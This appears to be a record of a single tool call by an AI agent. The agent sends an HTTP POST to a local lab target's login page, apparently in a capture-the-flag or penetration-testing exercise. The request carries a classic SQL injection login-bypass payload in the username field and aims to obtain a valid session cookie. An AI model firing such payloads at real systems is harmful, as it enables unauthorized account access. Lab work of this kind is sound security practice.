# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应是否为Success并获取有效Session Cookie","directly_call_identifier":"try_or_sqli_login_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' OR '1'='1\u0026password=anything\u0026submit=submit","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32797/index.php"},"next_movements":[{"id":"try_sqli_login_bypass","op":"doing"}]}
```

